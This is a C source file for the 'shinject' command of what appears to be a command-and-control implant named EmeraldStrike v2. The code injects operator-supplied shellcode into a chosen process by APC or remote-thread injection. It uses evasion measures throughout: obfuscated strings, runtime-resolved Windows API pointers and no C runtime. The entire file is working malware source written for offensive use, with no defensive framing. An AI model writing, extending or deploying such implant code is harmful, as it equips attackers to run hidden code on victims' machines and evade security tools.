// EmeraldStrike v2 — shinject command (src/commands/cmd_shinject.cc)
//
// Wire (frozen, translator _CMD_SCHEMAS["shinject"]):
//   pid:int32 -> shellcode_data:b64 -> technique:string
// The agent parses IN ORDER. technique "" (empty) = build default = apc;
// "apc"/"crt" select the injection engine TU at runtime (both techniques
// are compiled unconditionally in v2 — see evasion/injection.h).

#include "config.h"
#ifdef INCLUDE_CMD_SHINJECT

#include "commands.h"
#include "common.h"
#include "evasion/injection.h"

// No-CRT decimal append: dst gets the decimal digits of v, returns the
// advanced pointer (v1 cmd_inject pattern — no sprintf under -nostdlib).
static char* _append_u32(char* p, DWORD v) {
    char tmp[16];
    int ti = 0;
    if (v == 0) { *p++ = '0'; return p; }
    while (v > 0) { tmp[ti++] = (char)('0' + (v % 10)); v /= 10; }
    for (int j = ti - 1; j >= 0; j--) *p++ = tmp[j];
    return p;
}

static VOID _append_str(char** p, const char* s) {
    while (*s) *(*p)++ = *s++;
}

VOID cmd_shinject(PINSTANCE inst, PPARSER args, PPACKAGE response) {
    // Wire order is the contract: pid -> shellcode_data -> technique.
    DWORD pid = parser_int32(args);
    DWORD sc_len = 0;
    BYTE* sc = parser_bytes(args, &sc_len);
    DWORD tech_len = 0;
    char* technique = parser_string(args, &tech_len);

    if (pid == 0 || !sc || sc_len == 0) {
        package_add_string(inst, response, XSTR("Usage: shinject <pid> <shellcode> [apc|crt]"));
        response->is_error = TRUE;
        return;
    }

    // Resolve the technique string against xstr'd literals (strcmp per the
    // no-CRT discipline; es_strcmp is the agent's own loop). Empty = apc.
    ES_INJECTION_TECHNIQUE tech = ES_INJECT_APC;
    if (technique && tech_len > 0) {
        if (es_strcmp(technique, XSTR("crt")) == 0) {
            tech = ES_INJECT_CRT;
        } else if (es_strcmp(technique, XSTR("apc")) != 0) {
            char errbuf[128] = {0};
            char* p = errbuf;
            _append_str(&p, "Unknown technique: '");
            // bounded copy — the wire string is not trusted (stack buffer)
            DWORD copy = tech_len < 64 ? tech_len : 64;
            for (DWORD i = 0; i < copy && technique[i]; i++) *p++ = technique[i];
            _append_str(&p, "' (expected apc or crt)");
            package_add_string(inst, response, errbuf);
            response->is_error = TRUE;
            return;
        }
    }

    // Open the target via the resolved Win32 pointer only (no static import).
    DWORD inject_step = 0;
    HANDLE hProcess = inst->Win32.OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) {
        char errbuf[128] = {0};
        char* p = errbuf;
        _append_str(&p, "OpenProcess(");
        p = _append_u32(p, pid);
        _append_str(&p, ") failed (technique ");
        _append_str(&p, tech == ES_INJECT_APC ? "apc" : "crt");
        _append_str(&p, ")");
        package_add_string(inst, response, errbuf);
        response->is_error = TRUE;
        return;
    }

    HANDLE hThread = NULL;
    if (tech == ES_INJECT_APC) {
        hThread = inject_apc(inst, hProcess, sc, sc_len, &inject_step);
    } else {
        hThread = inject_crt(inst, hProcess, sc, sc_len, &inject_step);
    }
    BOOL ok = (hThread != NULL);

    if (ok) {
        package_add_string(inst, response, tech == ES_INJECT_APC
            ? XSTR("Shellcode injected via apc (Early Bird QueueUserAPC)")
            : XSTR("Shellcode injected via crt (CreateRemoteThread)"));
    } else {
        char errbuf[128] = {0};
        char* p = errbuf;
        _append_str(&p, "Injection via ");
        _append_str(&p, tech == ES_INJECT_APC ? "apc" : "crt");
        _append_str(&p, " failed at step ");
        p = _append_u32(p, inject_step);
        DWORD gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
        _append_str(&p, " GLE=");
        p = _append_u32(p, gle);
        package_add_string(inst, response, errbuf);
        response->is_error = TRUE;
    }

    if (hThread) inst->Win32.CloseHandle(hThread);
    inst->Win32.CloseHandle(hProcess);
}

#endif // INCLUDE_CMD_SHINJECT